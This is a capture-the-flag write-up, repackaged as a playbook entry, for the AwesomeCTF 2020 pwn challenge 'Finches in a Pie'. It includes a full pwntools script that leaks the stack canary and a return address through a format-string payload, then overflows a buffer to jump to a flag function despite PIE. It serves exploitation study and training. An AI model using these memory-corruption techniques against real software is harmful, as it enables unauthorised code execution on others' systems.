# Finches in a Pie

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0757C06995281EBE`
> Repository: apoirrier/CTFs-writeups
> Original path: AwesomeCTF2020/PWN/FinchesPIE.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/AwesomeCTF2020/PWN/FinchesPIE.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** AwesomeCTF 2020
**Difficulty:** 

## Description

This problem is extremely similar to Finches in a Stack, except that PIE is enabled.

## Concept

Reproduce the documented solution for Finches in a Pie and recover the flag.

## Objective

Reproduce the documented solution for Finches in a Pie and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Solution

## Tools

python, pwntools

## Phases

### exploitation: Solution

The exploit is the same, except that we also leak the return address (to main), and deduce from it and the constant offset the address of flag. Flag:

```python
from pwn import *

sh = remote('{target_ip}', 52692)

print(sh.recvuntil("name?").decode())

# Leak canary and ret address
offset_canary = 11
offset_ret = 15
payload = "%{}$p %{}$p".format(offset_canary, offset_ret)
sh.sendline(payload)

print(sh.recvuntil("you, ").decode(), end="")
answer = sh.recvuntil("!").decode()
print(answer)
answer = answer.split("!")[0]
canary = int(answer.split(" ")[0], 16)
ret_addr = int(answer.split(" ")[1], 16)

# Overflow
offset_canary = 4*6+1
offset_ret = 3*4
offset_flag = 0x56556209 - 0x565563d9
print(sh.recvuntil("cake?").decode())
payload = b" "*offset_canary + p32(canary) + b" "*offset_ret + p32(ret_addr + offset_flag) + "".join([str(i)*4 for i in range(9)]).encode()

sh.sendline(payload)

sh.interactive()
```

**Expected:** return address (to main), and deduce from it and the constant offset the address of flag.

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `AwesomeCTF2020/PWN/FinchesPIE.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/AwesomeCTF2020/PWN/FinchesPIE.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
